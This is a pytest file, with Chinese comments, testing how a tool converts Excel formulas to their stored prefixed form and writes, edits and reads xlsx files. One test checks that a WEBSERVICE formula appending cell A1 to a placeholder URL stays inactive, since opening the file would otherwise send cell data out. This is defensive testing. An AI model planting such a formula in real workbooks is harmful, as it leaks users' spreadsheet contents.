"""公式的平常写法 ↔ 文件里的存法（sheet_formulas），以及写表格 / 改表格 / 读表格时用没用上。

STORED 里右边那列不是推的：2026-12-17 让真 Excel 把左边的公式写进格子、存盘，从文件里抄出来的。
"""
import io
import re
import zipfile

import openpyxl
import pytest
from openpyxl.worksheet.formula import ArrayFormula

from src import doc_writers as W
from src import sheet_formulas as F
from src import sheet_values, tools

STORED = {
    "XLOOKUP(2,A1:A3,B1:B3)": ("_xlfn.XLOOKUP(2,A1:A3,B1:B3)", False),
    "XLOOKUP(A1:A2,A1:A3,B1:B3)": ("_xlfn.XLOOKUP(A1:A2,A1:A3,B1:B3)", True),
    "XLOOKUP(2,A1:A3,A1:B3)": ("_xlfn.XLOOKUP(2,A1:A3,A1:B3)", True),
    "filter(A1:A3,A1:A3>1)": ("_xlfn._xlws.FILTER(A1:A3,A1:A3>1)", True),
    "SUM(FILTER(A1:A3,A1:A3>1))": ("SUM(_xlfn._xlws.FILTER(A1:A3,A1:A3>1))", True),
    "SUM(D1#)": ("SUM(_xlfn.ANCHORARRAY(D1))", False),
    "SUM('别 的'!D1#)": ("SUM(_xlfn.ANCHORARRAY('别 的'!D1))", False),
    "LET(x,2,y,x+1,x*y)": ("_xlfn.LET(_xlpm.x,2,_xlpm.y,_xlpm.x+1,_xlpm.x*_xlpm.y)", False),
    "LET(q,FILTER(A1:A3,A1:A3>1),SUM(q))": ("_xlfn.LET(_xlpm.q,_xlfn._xlws.FILTER(A1:A3,A1:A3>1),SUM(_xlpm.q))", True),
    "LET(a,1,LAMBDA(a,a+1)(a))": ("_xlfn.LET(_xlpm.a,1,_xlfn.LAMBDA(_xlpm.a,_xlpm.a+1)(_xlpm.a))", True),
    "LAMBDA(a,[b],ISOMITTED(b))(1)": ("_xlfn.LAMBDA(_xlpm.a,_xlop.b,_xlfn.ISOMITTED(_xlpm.b))(1)", True),
    "MAKEARRAY(2,2,LAMBDA(r,c,r*c))": ("_xlfn.MAKEARRAY(2,2,_xlfn.LAMBDA(_xlpm.r,_xlpm.c,_xlpm.r*_xlpm.c))", True),
    "GROUPBY(A1:A3,B1:B3,SUM)": ("_xlfn.GROUPBY(A1:A3,B1:B3,_xleta.SUM)", True),
    "BYROW(A1:B3,CONCAT)": ("_xlfn.BYROW(A1:B3,_xleta.CONCAT)", True),
    "SORT(A1:A3)+@A1:A3": ("_xlfn._xlws.SORT(A1:A3)+_xlfn.SINGLE(A1:A3)", True),
    'IFNA(XLOOKUP(9,A1:A3,B1:B3),"FILTER(无)")': ('_xlfn.IFNA(_xlfn.XLOOKUP(9,A1:A3,B1:B3),"FILTER(无)")', False),
}


@pytest.mark.parametrize("written", STORED)
def test_matches_what_excel_itself_stores(written):
    stored, spills = STORED[written]
    assert F.to_stored("=" + written) == ("=" + stored, spills)
    assert F.to_stored("=" + stored)[0] == "=" + stored, "已经是存法的再换一次不变"
    assert F.to_shown("=" + stored).upper() == "=" + written.upper()


@pytest.mark.parametrize("formula", [
    "=SUM(B2:B9)", '=A1&"XLOOKUP("', "=表1[[#This Row],[SORT(]]*2", "='SORT(a)'!A1", "=[1]S!A1", "=NETWORKDAYS.INTL(A1,B1)",
    "=IF(A1=#N/A,1,2)", "={1,2;3,4}", "=MYSORT(A1)", "=sort!A1", "=A1:INDEX(A:A,5)", "=SORT(A1:A3", "=#REF!+1", "=销售!B2*1.5E+3"])
def test_everything_else_is_left_alone(formula):
    assert F.to_stored(formula) == (formula, False)


def test_network_functions_are_not_activated():
    """加了前缀，用户一打开文件它就真的去取、把格子里的内容带出去：宁可显示 #NAME?。"""
    for formula in ('=WEBSERVICE("http://x?"&A1)', '=IMAGE("http://x")', '=STOCKHISTORY("MSFT",1)'):
        assert F.to_stored(formula)[0] == formula


def test_shown_text_in_strings_is_kept():
    assert F.to_shown('=_xlfn.CONCAT("_xlfn.",A1)') == '=CONCAT("_xlfn.",A1)'


# ── 写、改、读 ──

def parts(data):
    z = zipfile.ZipFile(io.BytesIO(data))
    return {n: z.read(n).decode("utf-8", "replace") for n in z.namelist() if n.endswith((".xml", ".rels"))}


SHEET = "xl/worksheets/sheet1.xml"
ROWS = [[3, "=SORT(A1:A3)", "=XLOOKUP(2,A1:A3,A1:A3)"], [1], [2]]


def build(rows=ROWS, **extra):
    return W.build_xlsx([{"name": "a", "rows": rows, "header": False, **extra}])[0]


def test_spilling_formula_is_marked_dynamic():
    p = parts(build())
    assert '<c r="B1" cm="1"><f t="array" ref="B1">_xlfn._xlws.SORT(A1:A3)</f>' in p[SHEET]
    assert "<f>_xlfn.XLOOKUP(2,A1:A3,A1:A3)</f>" in p[SHEET]
    assert "XLDAPR" in p["xl/metadata.xml"] and "metadata.xml" in p["[Content_Types].xml"]
    assert "sheetMetadata" in p["xl/_rels/workbook.xml.rels"]
    assert "xl/metadata.xml" not in parts(build([[1, "=SUM(A1:A1)"]])), "没有这类公式就不加"


def spilled():
    """铺开成 1、2、3 的样子（Excel 算过、填好的）。"""
    return W.place_spills(build(), ".xlsx", {("a", 1, 2): [[("n", "1")], [("n", "2")], [("str", "=三")]]})


def test_spilled_cells_hold_their_values():
    data = spilled()
    assert 'cm="1"><f t="array" ref="B1:B3">' in parts(data)[SHEET]
    ws = openpyxl.load_workbook(io.BytesIO(data))["a"]
    assert ws["B2"].value == 2 and ws["B3"].value == "=三" and ws["B3"].data_type == "s", "= 开头的文字还是文字"


def test_editing_lets_the_formula_spill_afresh():
    """铺开的格在文件里是普通的数：留着的话，重算时会被自己上次的结果挡住（#SPILL!）。"""
    data, _ = W.edit_xlsx(spilled(), [{"op": "set", "cell": "D1", "value": 9}, {"op": "rename_sheet", "sheet": "a", "new_name": "改名"}])
    p = parts(data)[SHEET]
    assert 'cm="1"><f t="array" ref="B1">_xlfn._xlws.SORT(A1:A3)</f>' in p, "标记还在，范围收回到公式那一格"
    ws = openpyxl.load_workbook(io.BytesIO(data))["改名"]
    assert ws["B2"].value is None and ws["B3"].value is None and ws["A2"].value == 1
    data, _ = W.edit_xlsx(spilled(), [{"op": "set", "cell": "B2", "value": "我要写这"}])
    assert openpyxl.load_workbook(io.BytesIO(data))["a"]["B2"].value == "我要写这", "改动在收回之后做，不会被清掉"


def test_old_style_array_formulas_are_not_turned_dynamic():
    wb = openpyxl.Workbook()
    wb.active["A1"] = ArrayFormula("A1:A2", "=ROW(A1:A2)")
    buf = io.BytesIO()
    wb.save(buf)
    data, _ = W.edit_xlsx(buf.getvalue(), [{"op": "set", "cell": "C1", "value": 1}])
    p = parts(data)
    assert 'ref="A1:A2">ROW(A1:A2)</f>' in p[SHEET] and "cm=" not in p[SHEET] and "xl/metadata.xml" not in p


def test_files_written_before_are_repaired_on_the_next_edit():
    """以前写的、没带前缀的：下次改这个文件时一起换对。"""
    wb = openpyxl.Workbook()
    wb.active["A1"] = "=IFS(B1>1,2)"
    buf = io.BytesIO()
    wb.save(buf)
    data, _ = W.edit_xlsx(buf.getvalue(), [{"op": "set", "cell": "B1", "value": 5}])
    assert "<f>_xlfn.IFS(B1&gt;1,2)</f>" in parts(data)[SHEET]


def test_text_starting_with_equals_is_text():
    """说明里写着「前面加一个 ' 就原样存文字」：以前还是被存成了公式，Excel 里显示 #NAME?。"""
    data = build([["'=不是公式", "'=SORT(A1)"]])
    assert "<f>" not in parts(data)[SHEET]
    data, _ = W.edit_xlsx(data, [{"op": "set", "cell": "C1", "value": "'=也不是"}])
    ws = openpyxl.load_workbook(io.BytesIO(data))["a"]
    assert [(c.value, c.data_type) for c in ws[1]] == [("=不是公式", "s"), ("=SORT(A1)", "s"), ("=也不是", "s")]


def test_reading_shows_formulas_the_ordinary_way(tmp_path):
    path = tmp_path / "a.xlsx"
    path.write_bytes(build([*ROWS, ["'=文字"]]))
    out = tools.read_file.func(str(path))
    assert "=SORT(A1:A3)" in out and "=XLOOKUP(2,A1:A3,A1:A3)" in out and "_xl" not in out
    assert "| =文字 |" in out, "不是公式的不写成「值（=公式）」"


def test_libreoffice_first_cell_is_not_passed_off_as_the_whole(monkeypatch):
    """LibreOffice 不会自动铺开，只算得出第一格：当作没算。"""
    from src import doc_convert, office_host
    seen = {}

    def convert(src, workdir, *a):
        seen["path"] = src
        return src
    monkeypatch.setattr(sheet_values, "_compute", sheet_values.real_compute)
    monkeypatch.setattr(office_host, "installed", lambda name: False)
    monkeypatch.setattr(doc_convert, "soffice_path", lambda: "soffice")
    monkeypatch.setattr(doc_convert, "libreoffice_convert", convert)
    monkeypatch.setattr(sheet_values, "_stored_results", lambda data: {("a", 1, 2): ("n", "1"), ("a", 1, 3): ("n", "2")})
    data, notes = sheet_values.with_results(build())
    assert "1 个公式格" in notes[0] and "还有 1 个公式格没拿到结果" in notes[1]
    assert re.search(r'ref="B1">[^<]*</f><v ?/?>(</v>)?</c>', parts(data)[SHEET]), "没算的那格空着"


def test_twenty_thousand_ordinary_formulas_are_quick():
    import time
    began = time.monotonic()
    for i in range(20000):
        F.to_stored(f"=SUM(B$2:B{i})*IF(A{i}>1,$C$1,0)")
    assert time.monotonic() - began < 2
